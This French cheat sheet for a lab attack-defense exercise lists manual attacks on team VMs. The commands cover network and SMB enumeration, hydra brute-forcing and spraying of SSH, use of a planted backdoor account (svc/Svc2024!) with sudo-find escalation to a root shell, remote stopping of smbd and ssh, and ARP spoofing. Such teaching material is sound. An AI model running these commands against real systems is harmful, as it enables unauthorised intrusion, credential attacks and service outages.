# Cheatsheet — attaques manuelles (Opération Dossier Classé)

À lancer depuis le **poste admin** (`10.10.10.1`) en SSH, contre une VM équipe.
Outils installés par `provision-admin.sh` : `nmap`, `smbclient`, `hydra`,
`sshpass`, `tcpdump`.

> **Cadre.** Uniquement dans le lab. Hors périmètre, accès sans autorisation =
> délit (art. 323-1 du Code pénal).

```bash
export CIBLE=10.10.10.20      # IP de l'équipe visée
```

---

## 1. Découverte réseau

```bash
nmap -sn 10.10.10.0/24                     # qui est en ligne
arp-scan -l                                # découverte L2 (si ping filtré)
nmap -sV -sC -p22,139,445 $CIBLE           # services + versions + scripts
```

## 2. Énumération SMB

```bash
smbclient -L //$CIBLE -N                   # partages visibles en anonyme
enum4linux-ng $CIBLE                        # énumération complète
rpcclient -U "" -N $CIBLE -c enumdomusers  # comptes via session null
nmap --script smb-protocols,smb-enum-shares,smb-enum-users $CIBLE
```
Signal fort : `smb-protocols` qui montre **SMBv1 / NT1** actif.

## 3. Accès au partage Samba

```bash
smbclient //$CIBLE/dossier -N                      # accès anonyme ?
smbclient //$CIBLE/dossier -N -c 'get secret.txt'  # récupérer le fichier
# avec identifiants :
smbclient //$CIBLE/dossier -U <user>%<pass> -c 'get secret.txt'
```

## 4. SSH — identifiants faibles / par défaut

```bash
# identifiants root par défaut (liste courte, PAS rockyou) :
printf 'root\ntoor\nadmin\npassword\n123456\nroot123\n' > /tmp/pw.txt
hydra -l root -P /tmp/pw.txt -t4 -f ssh://$CIBLE

# spraying sur les comptes énumérés :
hydra -L /tmp/users.txt -P /tmp/pw.txt -t4 ssh://$CIBLE
```
Si `root/root` marche et `PermitRootLogin yes` → partie pliée.

## 5. Compte caché (backdoor) → root via GTFOBins

Le provisioning plante un compte caché `svc` / `Svc2024!` avec un `sudo`
NOPASSWD sur `find`. On s'y connecte, puis on escalade :

```bash
sshpass -p 'Svc2024!' ssh svc@$CIBLE                     # session interactive
sudo -n /usr/bin/find . -maxdepth 0 -exec /bin/sh \;     # -> shell root
# ou en une ligne, vérifier le root obtenu :
sshpass -p 'Svc2024!' ssh svc@$CIBLE "sudo -n find . -maxdepth 0 -exec id \;"
```

## 6. Élévation de privilèges (cas général)

Une fois un compte quelconque obtenu :

```bash
sudo -l                                    # commandes sudo autorisées -> GTFOBins
find / -perm -4000 -type f 2>/dev/null     # binaires SUID -> GTFOBins
getcap -r / 2>/dev/null                     # capabilities (cap_setuid...)
```
Réfs d'escalade : <https://gtfobins.github.io>.

## 7. Capturer le dossier (le win)

Une fois un shell root obtenu (par n'importe quel chemin) :
```bash
find / -name 'secret*' 2>/dev/null ; grep -rI 'FLAG{' / 2>/dev/null ; cat /opt/dossier/secret.txt
```

## 8. Arrêter un service (via le compte caché)

```bash
# arrêt différé (ne coupe pas la session SSH de l'attaquant) :
sshpass -p 'Svc2024!' ssh svc@$CIBLE \
  "sudo -n find . -maxdepth 0 -exec systemd-run --on-active=2 systemctl stop smbd \;"
# idem pour SSH : remplacer 'smbd' par 'ssh'
```
Effet : la dispo de l'équipe chute sur le dashboard jusqu'à ce qu'elle redémarre.

## 9. Réutilisation d'identifiants

Un mot de passe trouvé sur un service vaut souvent sur l'autre : teste tout
identifiant SSH sur Samba (`smbclient -U user%pass`) et inversement.

## 10. Avancé — « même réseau »

```bash
# capture d'un transfert SMB en clair (SMBv1), puis reconstruction :
tcpdump -i eth0 -w /tmp/smb.pcap port 445     # Wireshark : Export Objects > SMB
# se placer on-path (ARP spoofing) :
bettercap -iface eth0                          # puis arp.spoof
```
Rentable surtout s'il y a un transfert SMB authentifié à intercepter. Leçon
défense : **segmenter** + **SMB3 + signature/chiffrement**.

---

## Boîte à outils Kali

Si le poste admin tourne sous **Kali**, tout ceci est **préinstallé** (les
`apt install` de `provision-admin.sh` deviennent inutiles).

- **Recon** : `nmap` (+ NSE `smb-*`, `ssh-*`), `netdiscover`, `arp-scan`, `autorecon`.
- **SMB** : `netexec` / `nxc` (ex-crackmapexec : null session, `--shares`, `--users`, spraying), `smbmap` (droits READ/WRITE par partage), `enum4linux-ng`, `rpcclient`, `impacket` (`lookupsid.py`).
- **SSH / brute** : `hydra`, `medusa`, `ncrack`, `patator` ; wordlists `/usr/share/wordlists/rockyou.txt` (garder une **liste courte** ici).
- **Privesc (post-foothold)** : `linpeas` / `linenum`, `pspy` ; réf <https://gtfobins.github.io>.
- **Hash** : `john`, `hashcat` (`-m 1000` pour les NTLM Samba via `pdbedit -L -w`), `hashid`.
- **Même réseau** : `wireshark` / `tshark` / `tcpdump`, `bettercap` / `ettercap` ; `responder` (peu utile en lab Linux).
- **Framework** : `metasploit` (optionnel, sans doute trop pour le niveau BTS).

Le trio qui change la donne par rapport aux commandes ci-dessus : **netexec**,
**smbmap**, **linpeas**. Non pertinents ici (cibles Linux) : evil-winrm, mimikatz.

---

## Rappels scoring (côté arbitre)

- Lire le dossier adverse (jeton exact) = capture.
- Garder SSH **et** Samba joignables tout du long (dispo = points, cf. dashboard).
- Interdits : détruire/renommer le dossier adverse, attaquer l'admin, DoS par
  saturation, agir hors du réseau du lab.
